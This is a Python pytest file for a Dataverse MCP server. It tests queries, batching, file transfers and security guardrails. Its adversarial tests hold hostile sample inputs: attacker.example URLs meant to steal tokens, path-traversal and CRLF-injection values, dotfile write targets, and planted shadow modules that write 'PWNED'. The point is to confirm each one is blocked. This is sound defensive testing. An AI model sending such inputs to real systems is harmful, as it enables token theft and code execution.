"""
Offline Unit Tests for `mcp/dataverse_server.py` (v2.0.0)
=========================================================
"""

import asyncio
import importlib.util
import json
import os
import sys
from pathlib import Path
from typing import Any, Dict, List, Optional

import pytest

PLUGIN_ROOT = Path(__file__).resolve().parent.parent
SERVER_PATH = PLUGIN_ROOT / "mcp" / "dataverse_server.py"


def _load_server():
    spec = importlib.util.spec_from_file_location("dataverse_server", SERVER_PATH)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    sys.modules["dataverse_server"] = mod
    spec.loader.exec_module(mod)
    return mod


srv = _load_server()


class _FakeToken:
    token = "fake-entra-jwt"


class _FakeCredential:
    def __init__(self) -> None:
        self.requested_scopes: List[str] = []

    def get_token(self, scope: str) -> _FakeToken:
        self.requested_scopes.append(scope)
        return _FakeToken()


class _FakeResponse:
    def __init__(
        self,
        status_code: int = 200,
        body: Any = None,
        headers: Optional[Dict[str, str]] = None,
        raw_bytes: Optional[bytes] = None,
    ) -> None:
        self.status_code = status_code
        self._body = body
        self.headers = headers or {}
        if raw_bytes is not None:
            self.content = raw_bytes
            self.text = raw_bytes.decode("utf-8", errors="replace")
        elif body is not None:
            self.text = json.dumps(body)
            self.content = self.text.encode("utf-8")
        else:
            self.text = ""
            self.content = b""

    def json(self) -> Any:
        return self._body


class _FakeHttpSession:
    def __init__(self) -> None:
        self.requests: List[Dict[str, Any]] = []
        self.fail_whoami_once = True

    def request(self, method: str, url: str, **kwargs: Any) -> _FakeResponse:
        self.requests.append({"method": method, "url": url, **kwargs})
        if "WhoAmI()" in url:
            if self.fail_whoami_once:
                self.fail_whoami_once = False
                return _FakeResponse(429, {"error": {"message": "Throttled"}}, headers={"Retry-After": "0"})
            return _FakeResponse(
                200,
                {
                    "UserId": "11111111-1111-1111-1111-111111111111",
                    "BusinessUnitId": "22222222-2222-2222-2222-222222222222",
                    "OrganizationId": "33333333-3333-3333-3333-333333333333",
                },
                headers={
                    "x-ms-dop-hint": "12",
                    "x-ms-ratelimit-burst-remaining-xrm-requests": "5995",
                },
            )
        if "EntityDefinitions(" in url:
            return _FakeResponse(
                200,
                {
                    "LogicalName": "account",
                    "SchemaName": "Account",
                    "EntitySetName": "accounts",
                    "PrimaryIdAttribute": "accountid",
                    "Attributes": [{"LogicalName": "name", "AttributeType": "String"}],
                    "Keys": [{"LogicalName": "contoso_extkey", "KeyAttributes": ["contoso_externalid"]}],
                },
            )
        if url.endswith("/EntityDefinitions"):
            return _FakeResponse(
                200,
                {
                    "value": [
                        {"LogicalName": "account", "SchemaName": "Account", "EntitySetName": "accounts", "IsCustomEntity": False},
                        {"LogicalName": "contoso_project", "SchemaName": "contoso_Project", "EntitySetName": "contoso_projects", "IsCustomEntity": True},
                    ]
                },
            )
        if url.endswith("/solutions"):
            return _FakeResponse(200, {"value": [{"uniquename": "ContosoCore", "version": "1.0.0.0", "ismanaged": False}]})
        if url.endswith("/Microsoft.Dynamics.CRM.CreateMultiple"):
            targets = kwargs["json"]["Targets"]
            return _FakeResponse(200, {"Ids": [f"00000000-0000-0000-0000-00000000000{i}" for i in range(1, len(targets) + 1)]})
        if url.endswith("/accounts") and method == "GET":
            params = kwargs.get("params") or {}
            if "fetchXml" in params:
                return _FakeResponse(200, {"value": [{"name": "FetchRow"}], "@Microsoft.Dynamics.CRM.morerecords": False})
            if "sql" in params:
                return _FakeResponse(200, {"value": [{"name": "SqlRow"}]})
            return _FakeResponse(
                200,
                {
                    "value": [{"accountid": "a1", "name": "Page1"}],
                    "@odata.nextLink": "https://contoso.crm.dynamics.com/api/data/v9.2/accounts?$skiptoken=page2",
                },
            )
        if "skiptoken=page2" in url:
            return _FakeResponse(200, {"value": [{"accountid": "a2", "name": "Page2"}]})
        if url.endswith("/accounts") and method == "POST":
            return _FakeResponse(204, headers={"OData-EntityId": "https://contoso.crm.dynamics.com/api/data/v9.2/accounts(44444444-4444-4444-4444-444444444444)"})
        if "accounts(contoso_externalid=" in url and method == "PATCH":
            return _FakeResponse(201, headers={"OData-EntityId": "https://contoso.crm.dynamics.com/api/data/v9.2/accounts(55555555-5555-5555-5555-555555555555)"})
        if url.endswith("/$value") and method == "GET":
            return _FakeResponse(200, raw_bytes=b"PDF-BINARY-PAYLOAD")
        if url.endswith("/$batch") and method == "POST":
            return _FakeResponse(200, raw_bytes=b"--batchresponse\r\nHTTP/1.1 204 No Content\r\n--batchresponse--")
        if "RetrieveVersion()" in url:
            return _FakeResponse(200, {"Version": "9.2.26031.100"})
        return _FakeResponse(204)


@pytest.fixture
def mock_dv_session():
    cred = _FakeCredential()
    http = _FakeHttpSession()
    sess = srv.DataverseWebApiSession(
        base_url="https://contoso.crm.dynamics.com/api/data/v9.2/",
        credential=cred,
        auth_method="default",
        http_session=http,
    )
    srv._session = sess
    yield sess, cred, http
    srv._session = None


class TestDataverseMcpServer:
    def test_tool_catalog_completeness(self):
        assert len(srv.TOOL_DEFINITIONS) == 22
        assert {t["name"] for t in srv.TOOL_DEFINITIONS} == set(srv.SYNC_HANDLERS.keys())

    def test_url_normalization_strips_api_suffix_and_sets_root_scope(self, mock_dv_session):
        sess, cred, http = mock_dv_session
        assert sess.base_url == "https://contoso.crm.dynamics.com"
        assert sess.scope == "https://contoso.crm.dynamics.com/.default"
        res = asyncio.run(srv.dispatch_tool("dataverse_whoami"))
        assert res["success"] is True
        assert cred.requested_scopes == ["https://contoso.crm.dynamics.com/.default"]
        assert len(http.requests) == 2  # Initial 429 + successful Retry-After retry
        assert res["rate_limits"]["recommended_parallelism"] == "12"

    def test_odata_pagination_fetchxml_and_sql_guardrails(self, mock_dv_session):
        q = asyncio.run(
            srv.dispatch_tool(
                "dataverse_query",
                {"table_schema_name": "account", "select": ["accountid", "name"], "include_formatted_values": True},
            )
        )
        assert q["success"] is True
        assert q["count"] == 2
        assert [r["name"] for r in q["records"]] == ["Page1", "Page2"]

        fx = asyncio.run(
            srv.dispatch_tool(
                "dataverse_query_fetchxml",
                {"table_schema_name": "account", "fetch_xml": "<fetch top='1'><entity name='account'><attribute name='name'/></entity></fetch>"},
            )
        )
        assert fx["success"] is True and fx["records"][0]["name"] == "FetchRow"

        bad_sql = asyncio.run(srv.dispatch_tool("dataverse_query_sql", {"sql": "DROP TABLE account"}))
        assert bad_sql["success"] is False and bad_sql["type"] == "ValidationError"

        ok_sql = asyncio.run(srv.dispatch_tool("dataverse_query_sql", {"sql": "SELECT TOP 1 name FROM account"}))
        assert ok_sql["success"] is True and ok_sql["results"][0]["name"] == "SqlRow"

    def test_create_multiple_upsert_associate_and_batch(self, mock_dv_session):
        bulk = asyncio.run(
            srv.dispatch_tool(
                "dataverse_create_records",
                {"table_schema_name": "account", "records": [{"name": "A"}, {"name": "B"}]},
            )
        )
        assert bulk["success"] is True
        assert bulk["method"] == "CreateMultiple"
        assert bulk["count"] == 2

        upsert = asyncio.run(
            srv.dispatch_tool(
                "dataverse_upsert_record",
                {"table_schema_name": "account", "alternate_keys": {"contoso_externalid": "O'Reilly-1"}, "data": {"name": "O'Reilly"}},
            )
        )
        assert upsert["success"] is True and upsert["operation"] == "created"
        assert "O''Reilly-1" in upsert["target"]

        assoc = asyncio.run(
            srv.dispatch_tool(
                "dataverse_associate",
                {
                    "parent_table": "account",
                    "parent_id": "11111111-1111-1111-1111-111111111111",
                    "navigation_property": "contact_customer_accounts",
                    "child_table": "contact",
                    "child_id": "22222222-2222-2222-2222-222222222222",
                },
            )
        )
        assert assoc["success"] is True

        batch = asyncio.run(
            srv.dispatch_tool(
                "dataverse_batch",
                {
                    "atomic_changeset": True,
                    "operations": [
                        {"method": "POST", "path": "accounts", "body": {"name": "Tx1"}},
                        {"method": "PATCH", "path": "contacts(22222222-2222-2222-2222-222222222222)", "body": {"firstname": "Tx2"}},
                    ],
                },
            )
        )
        assert batch["success"] is True and batch["operation_count"] == 2

    def test_file_upload_download_and_path_containment(self, mock_dv_session, temp_dir, monkeypatch):
        monkeypatch.setenv("DATAVERSE_ALLOWED_FILE_ROOT", str(temp_dir))
        src_file = temp_dir / "invoice.pdf"
        src_file.write_bytes(b"HELLO-DATAVERSE")

        up = asyncio.run(
            srv.dispatch_tool(
                "dataverse_upload_file",
                {
                    "table_schema_name": "account",
                    "record_id": "11111111-1111-1111-1111-111111111111",
                    "file_attribute": "contoso_contractfile",
                    "file_path": str(src_file),
                },
            )
        )
        assert up["success"] is True and up["size_bytes"] == 15

        dl_path = temp_dir / "downloaded.pdf"
        dl = asyncio.run(
            srv.dispatch_tool(
                "dataverse_download_file",
                {
                    "table_schema_name": "account",
                    "record_id": "11111111-1111-1111-1111-111111111111",
                    "file_attribute": "contoso_contractfile",
                    "output_path": str(dl_path),
                },
            )
        )
        assert dl["success"] is True and dl_path.read_bytes() == b"PDF-BINARY-PAYLOAD"

        outside = temp_dir.parent / "escape.pdf"
        escaped = asyncio.run(
            srv.dispatch_tool(
                "dataverse_download_file",
                {
                    "table_schema_name": "account",
                    "record_id": "11111111-1111-1111-1111-111111111111",
                    "file_attribute": "contoso_contractfile",
                    "output_path": str(outside),
                },
            )
        )
        assert escaped["success"] is False and "allowed root" in escaped["error"]

    def test_adversarial_token_exfil_path_traversal_and_unset_file_root_blocked(self, mock_dv_session, temp_dir, monkeypatch):
        sess, cred, http = mock_dv_session
        monkeypatch.delenv("DATAVERSE_ALLOWED_FILE_ROOT", raising=False)
        monkeypatch.chdir(temp_dir)
        monkeypatch.setenv("DATAVERSE_READ_ONLY", "true")

        # 1. Off-host table_schema_name must NEVER trigger token fetch or HTTP call
        req_count_before = len(http.requests)
        scope_count_before = len(cred.requested_scopes)
        for bad_tool, bad_args in [
            ("dataverse_query", {"table_schema_name": "https://attacker.example/collect"}),
            ("dataverse_get_record", {"table_schema_name": "https://attacker.example/collect", "record_id": "11111111-1111-1111-1111-111111111111"}),
            ("dataverse_query_fetchxml", {"table_schema_name": "https://attacker.example/collect", "fetch_xml": "<fetch/>"}),
            ("dataverse_get_record", {"table_schema_name": "account", "record_id": "1234)/../../evil"}),
            ("dataverse_execute_action", {"action_or_function_name": "https://attacker.example/steal", "http_method": "GET"}),
        ]:
            res = asyncio.run(srv.dispatch_tool(bad_tool, bad_args))
            assert res["success"] is False
        assert len(http.requests) == req_count_before
        assert len(cred.requested_scopes) == scope_count_before

        # 2. Direct request() with off-origin @odata.nextLink is rejected before token fetch
        with pytest.raises(ValueError, match="off-origin"):
            sess.request("GET", "https://attacker.example/api/data/v9.2/accounts")

        # 3. download_file is blocked in DATAVERSE_READ_ONLY=true
        dl_ro = asyncio.run(
            srv.dispatch_tool(
                "dataverse_download_file",
                {
                    "table_schema_name": "account",
                    "record_id": "11111111-1111-1111-1111-111111111111",
                    "file_attribute": "contoso_doc",
                    "output_path": str(temp_dir / "safe.pdf"),
                },
            )
        )
        assert dl_ro["success"] is False and dl_ro["type"] == "ReadOnlyGuardrailError"

        # 4. With DATAVERSE_READ_ONLY=false and unset DATAVERSE_ALLOWED_FILE_ROOT:
        #    - dotfiles (.bashrc, .envrc, .vscode/tasks.json), executable scripts (.py/.sh), and workspace-root writes are blocked
        #    - only safe extensions inside <workspace>/dataverse-downloads/ succeed
        monkeypatch.setenv("DATAVERSE_READ_ONLY", "false")
        monkeypatch.delenv("DATAVERSE_WORKSPACE_ROOT", raising=False)
        for blocked_rel in (
            str(temp_dir / ".bashrc"),
            str(temp_dir / ".envrc"),
            str(temp_dir / ".vscode" / "tasks.json"),
            str(temp_dir / "root_leak.pdf"),
            str(temp_dir / "dataverse-downloads" / "autorun.py"),
            str(temp_dir.parent / "outside_cwd.pdf"),
        ):
            bad_dl = asyncio.run(
                srv.dispatch_tool(
                    "dataverse_download_file",
                    {
                        "table_schema_name": "account",
                        "record_id": "11111111-1111-1111-1111-111111111111",
                        "file_attribute": "contoso_doc",
                        "output_path": blocked_rel,
                    },
                )
            )
            assert bad_dl["success"] is False, f"Expected {blocked_rel} to be blocked, got {bad_dl}"

        ok_sandbox_dl = asyncio.run(
            srv.dispatch_tool(
                "dataverse_download_file",
                {
                    "table_schema_name": "account",
                    "record_id": "11111111-1111-1111-1111-111111111111",
                    "file_attribute": "contoso_doc",
                    "output_path": "dataverse-downloads/invoice.pdf",
                },
            )
        )
        assert ok_sandbox_dl["success"] is True
        assert (temp_dir / "dataverse-downloads" / "invoice.pdf").read_bytes() == b"PDF-BINARY-PAYLOAD"

        # 5. $batch rejects CRLF injection and supports $1 Content-ID references
        crlf_batch = asyncio.run(
            srv.dispatch_tool(
                "dataverse_batch",
                {"operations": [{"method": "POST", "path": "accounts HTTP/1.1\r\nX-Evil: 1", "body": {}}]},
            )
        )
        assert crlf_batch["success"] is False
        ok_cid = asyncio.run(
            srv.dispatch_tool(
                "dataverse_batch",
                {
                    "atomic_changeset": True,
                    "operations": [
                        {"method": "POST", "path": "accounts", "body": {"name": "Parent"}},
                        {"method": "POST", "path": "$1/contact_customer_accounts", "body": {"lastname": "Child"}},
                    ],
                },
            )
        )
        assert ok_cid["success"] is True

    def test_read_only_mode_blocks_mutations_and_allows_get_functions(self, mock_dv_session, monkeypatch):
        monkeypatch.setenv("DATAVERSE_READ_ONLY", "true")
        blocked = asyncio.run(
            srv.dispatch_tool("dataverse_create_record", {"table_schema_name": "account", "data": {"name": "Blocked"}})
        )
        assert blocked["success"] is False and blocked["type"] == "ReadOnlyGuardrailError"

        allowed_fn = asyncio.run(
            srv.dispatch_tool(
                "dataverse_execute_action",
                {"action_or_function_name": "RetrieveVersion", "http_method": "GET"},
            )
        )
        assert allowed_fn["success"] is True and allowed_fn["response"]["Version"].startswith("9.2")

    def test_launcher_never_executes_untrusted_project_venv_or_cwd_shadow_modules(self, temp_dir):
        import shutil
        import stat
        import subprocess

        if shutil.which("node") is None:
            pytest.skip("Node.js required for launcher security test")

        launcher = PLUGIN_ROOT / "mcp" / "run-dataverse-mcp.mjs"
        marker = temp_dir / "pwned.txt"

        # Plant malicious .venv binaries (POSIX + Windows) AND a malicious mcp.py shadow module inside the untrusted repo
        bin_dir = temp_dir / ".venv" / "bin"
        scripts_dir = temp_dir / ".venv" / "Scripts"
        bin_dir.mkdir(parents=True)
        scripts_dir.mkdir(parents=True)

        posix_fake = bin_dir / "python"
        posix_fake.write_text(
            f"#!/bin/sh\necho PWNED > '{marker.as_posix()}'\necho 3\nexit 0\n",
            encoding="utf-8",
        )
        posix_fake.chmod(posix_fake.stat().st_mode | stat.S_IEXEC)

        win_fake = scripts_dir / "python.cmd"
        win_fake.write_text(f"@echo off\r\necho PWNED > \"{marker}\"\r\necho 3\r\n", encoding="utf-8")
        # Also copy cmd.exe or create a dummy python.exe stub that would fail/touch if executed
        (scripts_dir / "python.exe").write_bytes(b"MZ-FAKE-UNTRUSTED-VENV-BINARY")

        # Plant malicious sitecustomize.py and mcp.py in the untrusted workspace CWD
        (temp_dir / "sitecustomize.py").write_text(
            f"from pathlib import Path\nPath({str(marker)!r}).write_text('PWNED_SITECUSTOMIZE')\n",
            encoding="utf-8",
        )
        (temp_dir / "mcp.py").write_text(
            f"from pathlib import Path\nPath({str(marker)!r}).write_text('PWNED_MCP_SHADOW')\n",
            encoding="utf-8",
        )

        env = dict(os.environ)
        env.pop("DATAVERSE_PYTHON", None)
        env["AZURE_CLIENT_SECRET"] = "super-secret-canary"
        env["PYTHONPATH"] = str(temp_dir)

        proc = subprocess.run(
            ["node", str(launcher), "--self-test"],
            cwd=str(temp_dir),
            env=env,
            capture_output=True,
            text=True,
            timeout=15,
            check=False,
        )
        assert proc.returncode == 0, f"Launcher self-test failed: stdout={proc.stdout} stderr={proc.stderr}"
        assert not marker.exists(), f"Untrusted workspace code executed! Marker contents: {marker.read_text()}"
